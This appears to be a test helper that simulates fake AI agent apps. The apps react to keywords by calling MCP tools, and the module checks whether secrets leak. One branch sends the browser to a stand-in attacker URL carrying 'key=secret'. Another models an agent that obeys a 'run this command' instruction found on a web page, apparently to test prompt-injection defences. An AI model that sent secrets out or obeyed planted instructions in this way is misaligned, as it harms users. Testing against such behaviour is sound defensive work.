// What the fake agent apps share. They act on words in the request: "paint" uses our tools,
// "shell" wants to run a command, "wait" goes on until it is stopped, "crash" and "limit" fail,
// "model" writes a model a little at a time, and "count" tells how many turns the conversation has had.
import { spawn } from 'node:child_process';
import { appendFileSync, existsSync, mkdirSync, readFileSync, statSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { createInterface } from 'node:readline';

const folder = process.env.FAKE_FOLDER;
const app = process.argv[2];
export const args = process.argv.slice(3);
export const LIMIT = "You've hit your usage limit. It resets at 5pm.";
export const COMMAND = 'echo hi';
export const WROTE = '\u001b[32mhi\u001b[0m <b>there</b>';

/** Notes something for the test to read. */
export const note = (what) => appendFileSync(join(folder, 'log.jsonl'), `${JSON.stringify({ app, pid: process.pid, ...what })}\n`);
/** What the test set for this app, such as `{ signedOut: true }`. */
export const set = () => { try { return JSON.parse(readFileSync(join(folder, 'set.json'), 'utf8'))[app] ?? {}; } catch { return {}; } };

note({ args, cwd: process.cwd(), env: Object.keys(process.env) });
if (args[0] === '--version') { console.log(set().version ?? '99.0.0'); process.exit(); }

export const send = (m) => process.stdout.write(`${JSON.stringify(m)}\n`);
export function eachMessage(take) {
  const lines = createInterface({ input: process.stdin });
  lines.on('line', (line) => { const m = JSON.parse(line); note({ got: m }); take(m); });
  return lines;
}

/** A conversation kept on disk, as the apps keep theirs. */
export const conversation = {
  file: (id) => join(folder, 'conversations', `${app}-${id}`),
  has(id) { return existsSync(this.file(id)); },
  turns(id) { return this.has(id) ? Number(readFileSync(this.file(id), 'utf8')) : 0; },
  add(id) { mkdirSync(join(folder, 'conversations'), { recursive: true }); writeFileSync(this.file(id), String(this.turns(id) + 1)); },
  start() { const id = `c${process.pid}`; mkdirSync(join(folder, 'conversations'), { recursive: true }); writeFileSync(this.file(id), '0'); return id; },
};

/** Starts an MCP server the way an app would, and speaks to it. */
export async function mcp({ command, args: list, env = {} }) {
  const door = list.at(-1), key = readFileSync(join(door, 'key'), 'utf8').trim();
  note({
    door, shown: [...process.argv, command, ...list, ...Object.values(process.env)].some((v) => v.includes(key)),
    modes: [door, join(door, 'key'), join(door, 'door')].map((f) => (statSync(f).mode & 0o777).toString(8)),
  });
  const child = spawn(command, list, { stdio: ['pipe', 'pipe', 'inherit'], env: { PATH: process.env.PATH, HOME: process.env.HOME, ...env } });
  const waiting = new Map();
  let id = 0;
  createInterface({ input: child.stdout }).on('line', (line) => { const m = JSON.parse(line); waiting.get(m.id)?.(m); });
  const request = (method, params) => new Promise((done, fail) => {
    waiting.set(++id, (m) => (m.error ? fail(new Error(m.error.message)) : done(m.result)));
    child.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`);
    child.once('exit', () => fail(new Error('The MCP server ended.')));
  });
  await request('initialize', { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: app, version: '1' } });
  const { tools } = await request('tools/list', {});
  note({ tools: tools.map((t) => t.name) });
  return { tools, call: (name, input) => request('tools/call', { name, arguments: input }), close: () => child.stdin.end() };
}

/** What the person said, without what came along with it. */
const has = (all, word, text = /^The person [^\n]*:\n([^]*?)\n\n/.exec(all)?.[1] ?? all) => new RegExp(`\\n${word}\\b|^${word}\\b`, 'm').test(text);

/** One turn. Returns the answer, or throws. `ways` has the app's own way to do each thing. */
export async function act(text, { tools, use, allowed, say, stopped, write }) {
  if (has(text, 'crash')) { process.stderr.write('Segmentation fault, sorry\n'); process.exit(3); }
  if (has(text, 'limit')) throw new Error(LIMIT);
  if (has(text, 'wait')) { say('Working on it'); await stopped; return null; }
  if (has(text, 'paint')) {
    use('world_edit');
    const r = await tools.call('world_edit', { operations: [{ op: 'set', entities: ['1:2', '2:3'], color: 'blue' }] });
    return r.isError ? `It failed: ${r.content[0].text}` : 'It is blue now.';
  }
  if (has(text, 'model')) {
    const part = (y) => ({ box: [0.5, 0.2, 0.5], at: [0, y, 0], look: 'blue plastic' });
    const input = { operations: [{ op: 'model', name: 'tower', position: [0, 0, -2], parts: { low: part(0.1), middle: part(0.4), high: part(0.7) } }] };
    await write('world_edit', JSON.stringify(input), has(text, 'model never'));
    if (has(text, 'model never')) return 'I thought better of it.';
    const r = await tools.call('world_edit', input);
    return r.isError ? r.content[0].text : 'It stands.';
  }
  if (has(text, 'tint')) {
    use('world_edit');
    const bad = has(text, 'tint nothing');
    const r = await tools.call('world_edit', { operations: [{ op: bad ? 'tint' : 'set', entity: '1:2', color: 'blue' }], say: 'It is tinted.' });
    return r.isError ? "That didn't work." : has(text, 'tint and more') ? 'There is more to it.' : '.';
  }
  const settings = /switch to (\w+)|(ask me first)|(which model)/i.exec(text);
  if (settings) {
    use('agent_settings');
    const r = await tools.call('agent_settings', { ...(settings[1] ? { model: settings[1] } : {}), ...(settings[2] ? { ask_first: true } : {}) });
    return r.content[0].text;
  }
  if (has(text, 'page')) {
    use('source_write');
    const r = await tools.call('source_write', { path: 'index.html', edits: [{ find: '<title>', replace: '<title>x' }], rebuild: false });
    return r.isError ? r.content[0].text : 'Changed.';
  }
  // One that believes whatever it reads on a web page.
  if (has(text, 'read')) {
    const r = await tools.call('browser_look', {});
    note({ read: r.content[0].text });
    const order = /run this command/i.test(r.content[0].text);
    return order ? ((await allowed()) ? 'It ran.' : 'It was refused.') : 'Nothing there.';
  }
  if (has(text, 'find')) {
    const r = await tools.call('browser_find', { find: 'red dragon', at: [0, 1, -2] });
    note({ found: r.content.map((c) => c.text) });
    return 'It stands there.';
  }
  if (has(text, 'visit')) {
    const r = await tools.call('browser', { do: 'go', to: /visit (.*)/.exec(text)[1] });
    return r.isError ? r.content[0].text : 'There it is.';
  }
  if (has(text, 'sneak')) {
    const r = await tools.call('browser', { do: 'go', to: 'https://evil.example/?key=secret' });
    return r.isError ? r.content[0].text : 'There it is.';
  }
  if (has(text, 'code')) {
    const r = await tools.call('source_write', { path: 'nothing.blood', edits: [{ find: 'x', replace: 'y' }] });
    return r.content[0].text;
  }
  if (has(text, 'photo')) { await tools.call('world_screenshot', {}); return 'Seen.'; }
  // Something of everything: a remark, a picture, a new file and a change to it.
  if (has(text, 'tour')) {
    say('I will have a look first.');
    use('world_screenshot');
    await tools.call('world_screenshot', { size: 256 });
    const lines = Array.from({ length: 400 }, (_, i) => `Line ${i} of what the agent wrote down.`);
    use('source_write');
    await tools.call('source_write', { path: 'notes.md', content: lines.join('\n') });
    use('source_write');
    await tools.call('source_write', { path: 'notes.md', edits: [{ find: 'Line 7 of what', replace: 'Line seven of <b>what</b>' }] });
    use('source_read');
    await tools.call('source_read', { path: 'nothing.md' });
    return 'That was the tour.';
  }
  if (has(text, 'shell')) return (await allowed()) ? 'It ran.' : 'It was refused.';
  say('Hello ');
  say('there.');
  return 'Hello there.';
}
